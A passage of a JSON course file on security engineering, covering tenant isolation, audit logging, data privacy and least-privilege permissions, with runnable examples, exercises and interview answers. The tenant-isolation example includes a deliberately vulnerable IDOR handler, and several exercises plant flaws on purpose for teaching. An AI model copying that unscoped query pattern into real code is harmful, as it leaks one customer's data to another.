        "answer": "Per-key-id usage metrics show zero use over a window longer than the longest legitimate gap, and any tokens it signed have passed their maximum lifetime. I would also demote it to verify-only first and watch for errors before deleting it, so rollback is a config change."
      },
      {
        "question": "What makes rotation fail in practice at a customer site?",
        "answer": "Hidden copies and slow consumers: secrets in forgotten scripts, a partner's server with the key hard-coded, jobs that only run monthly. I inventory every consumer up front, announce a window, support an overlap long enough for the slowest one, and keep a clear rollback."
      }
    ],
    "relatedTopics": [
      "secrets-manager",
      "credential-management",
      "webhook-signature-verification",
      "encryption-in-transit"
    ],
    "keywords": [
      "rotation",
      "secrets",
      "key id",
      "kid",
      "HMAC",
      "overlap",
      "short-lived credentials"
    ]
  },
  {
    "id": "tenant-isolation",
    "title": "Tenant isolation",
    "level": "advanced",
    "description": "Phase 7 (Security engineering): make sure one customer can never see or change another customer's data.",
    "explanation": "In a **multi-tenant** system, many customers (**tenants**) share one application and often one database. **Tenant isolation** is the guarantee that a request made for tenant A can only read or write tenant A's data. A break is a cross-customer data leak, one of the most damaging B2B failures, and it is typically a bug in ordinary code, not an exotic attack.\n\nThe classic bug is **IDOR** (insecure direct object reference, also called broken object-level authorization): the endpoint takes an id from the request, loads the row by id, and returns it without checking that it belongs to the caller. Guessing or iterating ids then walks into other tenants' data. The rule: the **tenant id comes from the verified session or token, never from the request body, URL or a header the client controls**, and every query is constrained by it.\n\nIsolation models, from cheapest to strongest:\n- **Shared tables with a `tenant_id` column**: cheapest and scalable, but every query must remember the filter.\n- **Database row-level security (RLS)**: the database adds the filter itself using a per-request setting, so a forgotten `WHERE` fails closed.\n- **Schema per tenant**: separate namespaces in one database; good for customization, harder to migrate at scale.\n- **Database or account per tenant**: strongest blast-radius control and per-tenant backup, restore, residency and encryption keys, at the highest cost.\n\nIsolation reaches beyond the main database: **caches** (prefix keys by tenant), **search indexes**, **file paths**, **background jobs and queue messages** (carry the tenant id), **exports**, and **noisy neighbours** (per-tenant quotas).\n\n**What actually goes wrong in production**\n- *A new endpoint forgets the filter* and returns another tenant's row. Defend in depth: a repository layer that requires a tenant context to build any query, RLS as a backstop, and a test that every route returns 404 for another tenant's id.\n- *Cache key without tenant*: `report:latest` is cached once and served to everyone. Namespace every key by tenant and review shared caches specially.\n- *Pooled connection keeps the previous tenant's setting* (with RLS): set it per transaction, reset on release, and fail closed when unset. Admin and migration roles that bypass RLS must be rare and audited.",
    "analogy": "An apartment building: shared walls, plumbing and lobby, but every door has its own lock, and the building manager does not hand out master keys casually.",
    "examples": [
      {
        "title": "IDOR versus a tenant-scoped query",
        "language": "python",
        "code": "import sqlite3\ndb = sqlite3.connect(\":memory:\")\ndb.execute(\"CREATE TABLE invoices (id INTEGER PRIMARY KEY, tenant_id TEXT, total INTEGER)\")\ndb.executemany(\"INSERT INTO invoices VALUES (?, ?, ?)\", [(1, \"acme\", 100), (2, \"globex\", 999)])\ndef get_invoice_vulnerable(session, request):\n    return db.execute(\"SELECT id, tenant_id, total FROM invoices WHERE id = ?\", (request[\"invoice_id\"],)).fetchone()\ndef get_invoice_fixed(session, request):\n    return db.execute(\n        \"SELECT id, tenant_id, total FROM invoices WHERE id = ? AND tenant_id = ?\",\n        (request[\"invoice_id\"], session[\"tenant_id\"]),\n    ).fetchone()\nacme_session = {\"tenant_id\": \"acme\"}\nguess_other_tenants_invoice = {\"invoice_id\": 2}\nprint(\"vulnerable:\", get_invoice_vulnerable(acme_session, guess_other_tenants_invoice))\nprint(\"fixed, other tenant:\", get_invoice_fixed(acme_session, guess_other_tenants_invoice))\nprint(\"fixed, own invoice:\", get_invoice_fixed(acme_session, {\"invoice_id\": 1}))",
        "explanation": "Two tenants' invoices in in-memory SQLite. The vulnerable handler trusts the invoice id alone, so acme reads globex's row. The fixed one adds `tenant_id` from the session, so another tenant's id looks like a missing row (return 404, not 403, so existence is not confirmed). Runs with `python3`.",
        "walkthrough": [
          {
            "code": "CREATE TABLE invoices (id INTEGER PRIMARY KEY, tenant_id TEXT, total INTEGER)",
            "explanation": "Every tenant-owned row carries its tenant id, and it is set when the row is created, from the session."
          },
          {
            "code": "WHERE id = ?",
            "explanation": "The vulnerable query: the caller picks the id, nothing ties the row to the caller."
          },
          {
            "code": "WHERE id = ? AND tenant_id = ?",
            "explanation": "The fix: the second value comes from `session`, which the server built after authentication, not from `request`."
          },
          {
            "code": "print(\"fixed, other tenant:\", ...)",
            "explanation": "Prints `None`. The handler should turn that into a 404."
          }
        ]
      },
      {
        "title": "Failure case: a forgotten filter, caught by row-level security (PostgreSQL)",
        "language": "sql",
        "code": "CREATE TABLE invoices (\n  id uuid PRIMARY KEY,\n  tenant_id uuid NOT NULL,\n  total_cents bigint NOT NULL\n);\n\nALTER TABLE invoices ENABLE ROW LEVEL SECURITY;\nALTER TABLE invoices FORCE ROW LEVEL SECURITY;\n\nCREATE POLICY tenant_isolation ON invoices\n  USING (tenant_id = NULLIF(current_setting('app.tenant_id', true), '')::uuid)\n  WITH CHECK (tenant_id = NULLIF(current_setting('app.tenant_id', true), '')::uuid);\n\nBEGIN;\nSELECT set_config('app.tenant_id', '3f6c1f0e-8a4b-4c55-9d1e-0b2f7a9c1d11', true);\nSELECT id, total_cents FROM invoices;\nCOMMIT;\n\nSELECT count(*) FROM invoices;",
        "explanation": "Not run here (needs PostgreSQL); syntax follows the documented RLS statements. The policy compares each row to a per-transaction setting, and `FORCE` applies it to the table owner too. If the app forgets to set the value, the expression is NULL and the query returns zero rows instead of everyone's data. `set_config(..., true)` is transaction-scoped, which is safe with pools. Superusers and BYPASSRLS roles skip policies, so the app must not use them."
      }
    ],
    "howItWorks": "A request flows through: authenticate, resolve the **tenant context** from the verified identity, then attach it to everything downstream (query builders, cache client, job enqueueing, log context). Code that touches tenant data should receive the context as a required argument, so forgetting it is a compile or test error, not a silent leak.",
    "whyItExists": "Multi-tenancy lets one deployment serve many customers cheaply, but it moves the trust boundary from the network into your own code. Isolation controls make one missed check non-fatal; one stack per customer is stronger but costlier.",
    "whenToUse": "Any shared system holding customer data. Start with a `tenant_id` and a mandatory tenant-scoped data layer; add RLS for defence in depth; move high-value or regulated tenants to a separate schema, database or account when contracts or risk demand it.",
    "whenNotToUse": "A separate database or stack per tenant is overkill for hundreds of small tenants with identical needs; it multiplies migrations and operations. RLS does not replace permissions inside a tenant.",
    "commonMistakes": [
      "Reading `tenant_id` from the request body, query string or a client-set header instead of the verified session.",
      "Filtering in the application after fetching rows, or in the UI only, instead of in the query.",
      "Scoping the main tables but not caches, search indexes, file paths, exports or background jobs.",
      "Using a database role that bypasses RLS (owner or superuser) for the app, which silently disables the policy.",
      "Making ids sequential and relying on obscurity; random ids help, but they are not authorization."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Classify each as shared-table, RLS, schema-per-tenant or database-per-tenant, and list one strength and one weakness of each."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement a small repository class in Python or JavaScript that requires a tenant id in its constructor and adds it to every query. Show that you cannot call a method without it."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a notes API with tenants and users. Take the tenant from a signed token, store `tenant_id` on every row, namespace the cache, and write a test suite that logs in as tenant A and requests tenant B's ids across every route."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: add an endpoint with no filter, a cache key without the tenant and a background job that loses the tenant id. Show each cross-tenant read, then fix them and add a failing-first test for each."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page isolation decision record: the model you chose and why, how tenant context flows, what the backstops are (RLS, tests, alerts), who can bypass isolation and how that is audited."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is IDOR and how do you prevent it in a multi-tenant API?",
        "answer": "It is accessing another user's object by supplying its id because the server never checks ownership. Prevent it by deriving the tenant (and user) from the verified session and constraining every query by it, returning 404 for rows outside the tenant."
      },
      {
        "question": "Compare shared tables with tenant_id, schema per tenant and database per tenant.",
        "answer": "Shared tables are cheapest and scale to many tenants but rely on every query being correct. Schema per tenant gives namespace separation and easier per-tenant export but harder migrations."
      },
      {
        "question": "How does row-level security help, and where does it fall short?",
        "answer": "The database enforces the tenant predicate on every statement, so a forgotten WHERE returns nothing instead of leaking, and it protects against bugs in any client. It falls short for roles that bypass it, for connection-pool state if the setting is not scoped to the transaction, and for non-database stores like caches and search."
      },
      {
        "question": "A customer reports seeing another company's data. What do you do?",
        "answer": "Treat it as a security incident: reproduce or identify the path quickly, and consider disabling the affected feature, then use audit and access logs to determine exactly which records were exposed and to whom. Fix the root cause with a test, notify affected customers according to contract and law, and review similar code paths and shared caches."
      },
      {
        "question": "How do you stop one tenant from degrading the others?",
        "answer": "Per-tenant rate limits and quotas, bounded queries and job concurrency, fair queueing, and metrics tagged by tenant so a heavy one is visible. For extreme cases, isolate that tenant on its own pool or database."
      },
      {
        "question": "How would you test isolation continuously?",
        "answer": "Seed at least two tenants in test and staging, and run an automated suite that authenticates as one and exercises every endpoint, cache and export against the other's ids, expecting not found."
      }
    ],
    "relatedTopics": [
      "multi-tenant-architecture",
      "attribute-based-access-control",
      "authentication-vs-authorization",
      "audit-logging"
    ],
    "keywords": [
      "multi-tenant",
      "IDOR",
      "row-level security",
      "RLS",
      "tenant_id",
      "broken object-level authorization"
    ]
  },
  {
    "id": "audit-logging",
    "title": "Audit logging",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): keep a trustworthy record of who did what, and when, for security and compliance.",
    "explanation": "An **audit log** is a record of security-relevant and business-relevant actions: **who** (the actor), **what** (the action), **on what** (the target), **when**, **from where** (IP, client, request id) and **the outcome**. It differs from a debug log: debug logs help engineers fix bugs and are noisy and short-lived; audit logs answer questions after the fact (\"who exported this customer's data?\", \"who made this user an admin?\") and are retained, protected and structured.\n\nWhat to record: authentication events (login, failure, MFA changes, password reset), permission and role changes, access to sensitive data, exports and downloads, deletions, configuration and API-key changes, and administrative or support access to a customer's account (including impersonation). Record both success and denial. Record **identifiers and changes** (old and new role), not secrets or full personal data: never log passwords, tokens, card numbers or full documents.\n\nProperties that make a log trustworthy:\n- **Append-only**: the application can add entries but not edit or delete them.\n- **Complete**: the write is part of the action (same transaction, or an outbox), so you cannot do the action without leaving a record.\n- **Tamper-evident**: entries are hash-chained or shipped to storage the app cannot modify, so alteration is detectable.\n- **Access-controlled and retained** per policy and law, and queryable by the customer where contracts require it.\n\n**What actually goes wrong in production**\n- *Sensitive data in the log*: a request body with a password or token is dumped into an entry, creating a second place to leak. Allow-list fields and test with seeded secrets.\n- *Log lost silently*: the audit write fails or is asynchronous and dropped under load, so the one event you needed is missing. Make the write part of the transaction or use a durable queue, and alert on failures.\n- *Log tampered with or fabricated*: an admin or attacker edits rows, or user input injects fake lines into a text log. Write structured JSON (never concatenated text), restrict write paths, and add hash chaining or external storage.",
    "analogy": "A building's visitor book: every entry is signed in, in order, and the visitors cannot tear out pages.",
    "examples": [
      {
        "title": "A structured audit entry with redaction",
        "code": "const crypto = require(\"node:crypto\");\nconst SENSITIVE = new Set([\"password\", \"token\", \"apiKey\", \"ssn\"]);\nconst redact = (details) =>\n  Object.fromEntries(Object.entries(details).map(([key, value]) => [key, SENSITIVE.has(key) ? \"[redacted]\" : value]));\nconst log = [];\nfunction record(actor, action, target, details = {}) {\n  const previousHash = log.length ? log[log.length - 1].hash : \"genesis\";\n  const entry = { at: new Date().toISOString(), actor, action, target, details: redact(details), previousHash };\n  entry.hash = crypto.createHash(\"sha256\").update(JSON.stringify(entry)).digest(\"hex\");\n  log.push(entry);\n}\n\nrecord(\"user:7\", \"role.change\", \"user:9\", { from: \"viewer\", to: \"admin\", token: \"abc123\" });\nconsole.log(log[0].details);",
        "explanation": "Each entry names actor, action and target, has a UTC timestamp, and passes details through a redaction filter on sensitive key names. Runs with `node`.",
        "walkthrough": [
          {
            "code": "const redact = (details) => Object.fromEntries(...)",
            "explanation": "Copies the details and masks sensitive keys, leaving the rest intact."
          },
          {
            "code": "const entry = { at, actor, action, target, details, previousHash };",
            "explanation": "A flat, structured record. Actor and target are ids, so the entry stays meaningful after names change."
          },
          {
            "code": "entry.hash = crypto.createHash(\"sha256\")...",
            "explanation": "Each entry's hash covers its content and the previous hash, which the next example uses to detect tampering."
          },
          {
            "code": "log.push(entry);",
            "explanation": "Append only. There is no update or delete function in this interface."
          }
        ]
      },
      {
        "title": "Failure case: detecting an edited entry with a hash chain",
        "code": "const crypto = require(\"node:crypto\");\nconst SENSITIVE = new Set([\"password\", \"token\", \"apiKey\", \"ssn\"]);\nconst redact = (details) =>\n  Object.fromEntries(Object.entries(details).map(([key, value]) => [key, SENSITIVE.has(key) ? \"[redacted]\" : value]));\nconst log = [];\nfunction record(actor, action, target, details = {}) {\n  const previousHash = log.length ? log[log.length - 1].hash : \"genesis\";\n  const entry = { at: new Date().toISOString(), actor, action, target, details: redact(details), previousHash };\n  entry.hash = crypto.createHash(\"sha256\").update(JSON.stringify(entry)).digest(\"hex\");\n  log.push(entry);\n}\nfunction verifyChain(entries) {\n  let previousHash = \"genesis\";\n  for (const [index, { hash, ...rest }] of entries.entries()) {\n    const recomputed = crypto.createHash(\"sha256\").update(JSON.stringify(rest)).digest(\"hex\");\n    if (rest.previousHash !== previousHash || recomputed !== hash) return index;\n    previousHash = hash;\n  }\n  return -1;\n}\nrecord(\"user:7\", \"role.change\", \"user:9\", { from: \"viewer\", to: \"admin\", token: \"abc123\" });\nrecord(\"user:7\", \"export.create\", \"report:4\");\nrecord(\"user:9\", \"login\", \"session:1\");\nconsole.log(log[0].details);\nconsole.log(\"intact:\", verifyChain(log));\nlog[1].actor = \"user:1\";\nconsole.log(\"first bad entry after edit:\", verifyChain(log));",
        "explanation": "The full script records three events, verifies the chain, then rewrites the actor of the second entry; verification returns the index of the first broken entry. A chain proves tampering only if the latest hash is stored where the attacker cannot rewrite it (separate system, write-once storage, signed checkpoint); someone controlling the whole log could recompute every hash. Runs with `node`."
      }
    ],
    "howItWorks": "The application emits an audit event at each sensitive action from one shared function, so the schema is uniform. The event is written in the same database transaction as the change (or through a transactional outbox), then shipped to a **separate, append-only store**: a write-once bucket, a log service with restricted delete rights, or a dedicated table the app role can only insert into.",
    "whyItExists": "Without a record you cannot answer who did what during an incident, a customer dispute or a compliance audit. Debug logs are not designed for this: they are incomplete, mutable and rotated away.",
    "whenToUse": "For every system with accounts, permissions or customer data, from day one for the events that matter (auth, access changes, exports, deletions, admin actions). Expose a tenant-scoped export when customers are enterprises.",
    "whenNotToUse": "Do not turn the audit log into a general event stream, an analytics store or a copy of request payloads; it becomes huge and holds sensitive data. Use product analytics or debug logging for those, and keep the audit schema narrow.",
    "commonMistakes": [
      "Logging secrets, tokens or full personal data inside the entry details.",
      "Writing audit entries asynchronously with no durability, so events vanish under load or crash.",
      "Recording display names or emails instead of stable ids, which break when users change or are deleted.",
      "Letting the application role update or delete audit rows, or letting admins rewrite them without a trace.",
      "Building log lines by string concatenation so user input can forge extra entries; write structured JSON."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "For a document-sharing app, list the ten events that belong in the audit log and the fields each needs."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement an `audit(actor, action, target, details)` function that writes JSON lines, adds a UTC timestamp and request id, and redacts a list of sensitive keys. Add a quick test with a seeded password."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: add audit logging to a small multi-tenant API (login, role change, export, delete) written in the same transaction as the change, with a tenant-scoped `GET /audit` endpoint that supports filtering by actor and date."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: kill the process mid-action, flood the log writer, inject a newline-containing username, and edit a stored row. Record which events were lost or forged, then add durability, structured encoding and tamper detection."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page audit logging policy: events covered, fields, what is never logged, storage and who can read or write it, retention period, how tamper evidence works, and how customers get their data."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is the difference between audit logs and application logs?",
        "answer": "Application logs help engineers debug and are high-volume, loosely structured and retained briefly. Audit logs are a deliberate, structured record of who did what to which object and when, retained for investigations and compliance, protected from modification and limited in content."
      },
      {
        "question": "How do you guarantee an action cannot happen without an audit entry?",
        "answer": "Write the entry in the same database transaction as the change, so both commit or neither does. When the log lives elsewhere, use a transactional outbox: the entry is stored with the change and a relay ships it with retries, which gives at-least-once delivery, so entries carry a unique id for deduplication."
      },
      {
        "question": "How do you make audit logs tamper-evident?",
        "answer": "Hash-chain the entries so each includes the previous hash, and periodically store the latest hash or a signed checkpoint in a system the app cannot modify. Combine that with insert-only database roles or write-once storage."
      },
      {
        "question": "What should never be written to an audit log?",
        "answer": "Passwords, tokens, API keys, full card numbers, full documents and unnecessary personal data. Log identifiers and the fact of access or change (such as old and new role) instead."
      },
      {
        "question": "An enterprise customer wants their audit trail in their SIEM. How do you deliver it?",
        "answer": "Offer a tenant-scoped export API with a stable schema and cursor-based pagination, and optionally a push to their endpoint or storage with signed deliveries and retries."
      },
      {
        "question": "Logs show an admin account deleted records, but the admin says they did not. What now?",
        "answer": "Check the entry's actor id, IP, session and request id, and correlate with authentication logs for that session. Consider session theft or shared credentials and verify the chain or external copy for tampering."
      }
    ],
    "relatedTopics": [
      "data-privacy",
      "tenant-isolation",
      "error-monitoring",
      "least-privilege-permissions"
    ],
    "keywords": [
      "audit log",
      "append-only",
      "tamper-evident",
      "hash chain",
      "SIEM",
      "compliance",
      "redaction"
    ]
  },
  {
    "id": "data-privacy",
    "title": "Data privacy",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): handle personal data lawfully by collecting little, protecting it, tracking where it flows and deleting it on time.",
    "explanation": "**Personal data (PII, personally identifiable information)** is anything that identifies or can be linked to a person: names, emails, phone numbers, IDs, IP addresses, device IDs, and free text that mentions them. Laws such as GDPR (EU) and CCPA (California) give people rights over it and give organisations duties. **Privacy** is about whether data should be collected and used at all; **security** is about protecting it once you have it. You need both, and a perfectly secure system can still violate privacy by collecting too much.\n\nAs a forward deployed engineer you copy, move and transform customer data all day: exports for a pilot, logs, test fixtures, prompts to an LLM vendor. Each copy is a new place the data can leak and a new place it must be deleted from. The working habits:\n- **Minimise**: collect and copy only the fields the task needs, for the stated purpose.\n- **Map**: know every place a person's data lives, including logs, caches, analytics, backups, search indexes and vendors (**sub-processors**).\n- **Limit**: access by role, and keep production data out of dev and test.\n- **Retain and delete**: set a retention period per data type and build deletion before you need it.\n\n**What actually goes wrong in production**\n- *PII in logs and traces*: a debug line prints the whole request body, and now emails sit in a log platform kept for a year and readable by everyone. Log IDs not values, mask at the logging layer, and set short log retention.\n- *Deletion that misses copies*: a user is erased from the main table but still appears in a support note, a search index and last night's export. Keep a registry of every store holding personal data and test deletion by searching for the value afterwards (second example). Backups usually age out on their schedule; document it.",
    "analogy": "Borrowing a neighbour's house key: take only what you need, say what it is for, guard it, and give it back when the job is done.",
    "examples": [
      {
        "title": "Pseudonymise personal data before it reaches a log or a prompt",
        "code": "const PATTERNS = [\n  [\"EMAIL\", /[\\w.+-]+@[\\w-]+\\.[\\w.-]+/g],\n  [\"PHONE\", /\\+?\\d[\\d\\s().-]{7,}\\d/g],\n];\n\nfunction pseudonymize(text) {\n  const vault = new Map();\n  let out = text;\n  for (const [label, pattern] of PATTERNS) {\n    out = out.replace(pattern, (match) => {\n      const token = `<${label}_${vault.size + 1}>`;\n      vault.set(token, match);\n      return token;\n    });\n  }\n  return { out, vault };\n}\n\nconst { out, vault } = pseudonymize(\"Call Jane on +44 20 7946 0958 or mail jane.doe@example.com\");\nconsole.log(out);\nconsole.log([...vault.keys()]);\nconst restored = out.replace(/<[A-Z]+_\\d+>/g, (token) => vault.get(token));\nconsole.log(restored);",
        "explanation": "Emails and phone numbers become tokens kept in a local vault, so the text is safe to log or send and can be mapped back inside your system. Regexes catch common formats only; treat this as one layer.",
        "walkthrough": [
          {
            "code": "const PATTERNS = [\n  [\"EMAIL\", /[\\w.+-]+@[\\w-]+\\.[\\w.-]+/g],\n  [\"PHONE\", /\\+?\\d[\\d\\s().-]{7,}\\d/g],\n];",
            "explanation": "Each entry pairs a label with a global regex for one kind of identifier."
          },
          {
            "code": "const vault = new Map();\nlet out = text;",
            "explanation": "The vault remembers token to original value."
          },
          {
            "code": "out = out.replace(pattern, (match) => {\n  const token = `<${label}_${vault.size + 1}>`;\n  vault.set(token, match);\n  return token;\n});",
            "explanation": "Every match is replaced by a numbered token and the original is stored."
          },
          {
            "code": "const restored = out.replace(/<[A-Z]+_\\d+>/g, (token) => vault.get(token));",
            "explanation": "Reversing the mapping restores the original text, which proves the data was pseudonymised, not destroyed."
          }
        ]
      },
      {
        "title": "Erasure that misses a copy, and a scan that catches it (runs against in-memory SQLite)",
        "code": "import sqlite3\n\ndb = sqlite3.connect(\":memory:\")\ndb.executescript(\"\"\"\ncreate table users(id integer primary key, email text);\ncreate table orders(id integer primary key, user_id integer, ship_to text);\ncreate table support_notes(id integer primary key, body text);\ninsert into users values (1, 'jane@example.com');\ninsert into orders values (10, 1, '1 High St');\ninsert into support_notes values (100, 'Jane (jane@example.com) called about order 10');\n\"\"\")\nREGISTRY = [(\"orders\", \"user_id\"), (\"users\", \"id\")]\n\ndef erase(user_id):\n    for table, column in REGISTRY:\n        db.execute(f\"delete from {table} where {column} = ?\", (user_id,))\n\ndef find_traces(needle):\n    hits = []\n    for (table,) in db.execute(\"select name from sqlite_master where type='table'\").fetchall():\n        for _, column, kind, *_ in db.execute(f\"pragma table_info({table})\").fetchall():\n            if kind.upper() == \"TEXT\":\n                count = db.execute(f\"select count(*) from {table} where {column} like ?\", (f\"%{needle}%\",)).fetchone()[0]\n                if count:\n                    hits.append((table, column, count))\n    return hits\n\nerase(1)\nprint(\"leftovers:\", find_traces(\"jane@example.com\"))",
        "language": "python",
        "explanation": "The registry knows about users and orders, so erase() clears them. The free-text support note was never registered, and find_traces() scans every text column and reports it."
      }
    ],
    "howItWorks": "Privacy handling is a lifecycle you build into the system, not a feature you add at the end.\n1. **Inventory**: list each personal field, why you hold it, where it flows and which vendors see it (a data map).\n2. **Collect minimally**: drop fields at the edge before they spread.\n3. **Protect**: encrypt in transit and at rest, restrict access, mask in logs and non-production.\n4. **Retain**: each store has a retention period and a job that enforces it.\n5. **Serve rights**: be able to export and delete one person's data across every store, on request, within the legal deadline (often about a month, varies by law).\n6. **Verify**: test that deletion and masking actually work.",
    "whyItExists": "People are harmed when personal data leaks or is misused, and laws impose fines and notification duties on the organisations responsible. For a customer, a privacy failure in your integration is a legal and trust problem, which makes privacy a delivery requirement, not an extra.",
    "whenToUse": "In every integration that reads, copies or sends customer, employee or end-user data, including exports for pilots, support tooling, analytics and prompts to LLM providers. Start at design time, because retrofitting a deletion path into six stores is far harder than planning it.",
    "whenNotToUse": "Data that is genuinely anonymous or purely synthetic is outside most privacy rules, but verify rather than assume, since re-identification is easier than people expect. Do not use privacy as a reason to skip logging altogether; the alternative is structured logs with IDs and masked values.",
    "commonMistakes": [
      "Copying production data into dev, test or a laptop for convenience; use synthetic or masked data instead.",
      "Logging full request and response bodies, then keeping them for a year.",
      "Sending personal data to a third-party AI service without checking its retention and training terms.",
      "Building deletion only for the main database and forgetting logs, caches, search indexes, exports and vendors.",
      "Calling hashed or tokenised data anonymous when a lookup table or simple guessing (hash of an email) can reverse it."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw a data map of where one user's email is stored, copied or sent in an app you know, tagging each as primary store, copy, log or vendor."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the redaction example to also mask 16-digit card-like numbers and a name list you supply, then write five test strings including one it should not change. Note one string where it fails."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a support-ticket export tool that takes a CSV with name, email, phone and notes, outputs a version safe to share with a vendor (pseudonymised, with the vault in a separate file), and a purge command that deletes rows older than 90 days."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: seed a SQLite database with one person in six places (two tables, a free-text note, a log file, a JSON export, a search table). Run your erase routine and a scanner."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page data handling record for an imaginary pilot: data fields and purpose, where stored, who has access, vendors, retention per store, how a deletion request is served, and who to contact. It should be something a customer privacy officer could sign off."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What does data minimisation mean in practice?",
        "answer": "Collect, copy and keep only the personal data the task actually needs, for as long as it needs it. In practice that means dropping fields at the edge, not exporting whole tables, using IDs instead of values in logs, and giving each store a retention period."
      },
      {
        "question": "What is the difference between anonymised and pseudonymised data?",
        "answer": "Anonymised data cannot reasonably be tied back to a person, so privacy law commonly does not apply, but true anonymisation is difficult. Pseudonymised data replaces identifiers with tokens while a key can reverse them, so it is still personal data, just lower risk."
      },
      {
        "question": "A customer asks to send production records to an LLM API for summarising. What do you do?",
        "answer": "First ask what fields are truly needed and drop the rest. Check the vendor's contract and terms for retention, training on inputs and region, and get the customer's privacy team to approve the processor."
      },
      {
        "question": "A user asks you to delete their data. Walk me through it.",
        "answer": "Verify the requester, then use the data map to find every store: databases, derived tables, caches, search indexes, logs, exports and vendors. Delete in each, scan for the identifier afterwards, and note that backups expire on their normal cycle."
      },
      {
        "question": "How do you test for PII leaking into logs?",
        "answer": "Run the app in a test with known fake identifiers (a unique email and phone), exercise the main flows including error paths, then grep the log output and traces for those values."
      },
      {
        "question": "The customer says GDPR does not apply because they are not in the EU. Do you accept that?",
        "answer": "No, not on my own say-so, and I would not argue the law either. Applicability depends on where the people are, not only where the company is, and other regimes may apply."
      }
    ],
    "relatedTopics": [
      "audit-logging",
      "call-recording-and-consent",
      "encryption-at-rest",
      "tenant-isolation"
    ],
    "keywords": [
      "PII",
      "GDPR",
      "minimisation",
      "retention",
      "pseudonymisation"
    ]
  },
  {
    "id": "least-privilege-permissions",
    "title": "Least-privilege permissions",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): give every user, service and token only the access it needs, on only the resources it needs, for only as long as it needs.",
    "explanation": "The **principle of least privilege** says each person, service or token gets the minimum access its job requires. A **permission** is the right to do an **action** (read, write, delete) on a **resource** (a table, a bucket, an API endpoint). A **principal** is whoever holds the permission: a user, a service account, a cloud role or an API key. The point is **blast radius**: when a credential leaks or code has a bug, the damage is limited to what that credential could do.\n\nIt applies on several axes, and a senior checks all of them:\n- **Actions**: read-only when reading is enough; separate roles for read, write and admin.\n- **Resources**: named tables, buckets or customers, not wildcards.\n- **Time**: short-lived credentials (a token that expires in an hour) beat keys that live for years. Grant elevated access just-in-time and remove it after.\n- **Network and context**: allow from known networks or identities, not the whole internet.\n\n**What actually goes wrong in production**\n- *Wildcard policy*: `Action: *` on `Resource: *` was used to unblock a deploy and never narrowed, so a leaked key can read every bucket. Lint policies in CI and fail on wildcards; review quarterly.\n- *Confused or escalating permissions*: a role that may create roles or pass roles to services (`iam:PassRole`) can grant itself more. Treat permissions that manage other permissions as admin-level.",
    "analogy": "A hotel key card that opens only your room and the gym, for the nights you booked, not every room in the building forever.",
    "examples": [
      {
        "title": "A deny-by-default policy check with action and resource matching",
        "code": "const policy = [\n  { effect: \"allow\", action: \"orders:read\", resource: \"orders/*\" },\n  { effect: \"allow\", action: \"reports:*\", resource: \"reports/*\" },\n];\n\nconst matches = (pattern, value) =>\n  pattern.endsWith(\"*\") ? value.startsWith(pattern.slice(0, -1)) : pattern === value;\n\nfunction isAllowed(policy, action, resource) {\n  const hits = policy.filter((rule) => matches(rule.action, action) && matches(rule.resource, resource));\n  if (hits.some((rule) => rule.effect === \"deny\")) return false;\n  return hits.some((rule) => rule.effect === \"allow\");\n}\n\nconsole.log(isAllowed(policy, \"orders:read\", \"orders/42\"));\nconsole.log(isAllowed(policy, \"orders:write\", \"orders/42\"));\nconsole.log(isAllowed(policy, \"reports:run\", \"reports/q3\"));\nconsole.log(isAllowed(policy, \"orders:read\", \"customers/7\"));",
        "explanation": "Rules allow orders:read on orders/* and any reports action on reports/*. Output is true, false, true, false: writing orders is denied because no rule allows it, and reading customers is denied because the resource does not match.",
        "walkthrough": [
          {
            "code": "const policy = [\n  { effect: \"allow\", action: \"orders:read\", resource: \"orders/*\" },\n  { effect: \"allow\", action: \"reports:*\", resource: \"reports/*\" },\n];",
            "explanation": "The policy is data: a list of rules, each with an effect, an action and a resource pattern."
          },
          {
            "code": "const matches = (pattern, value) =>\n  pattern.endsWith(\"*\") ? value.startsWith(pattern.slice(0, -1)) : pattern === value;",
            "explanation": "A pattern ending in * matches any value with that prefix."
          },
          {
            "code": "const hits = policy.filter((rule) => matches(rule.action, action) && matches(rule.resource, resource));",
            "explanation": "Collect the rules that apply to this exact request: both the action and the resource must match."
          },
          {
            "code": "return hits.some((rule) => rule.effect === \"allow\");",
            "explanation": "Allowed only if an allow rule matched."
          }
        ]
      },
      {
        "title": "Linting an IAM-style policy for wildcards and escalation paths",
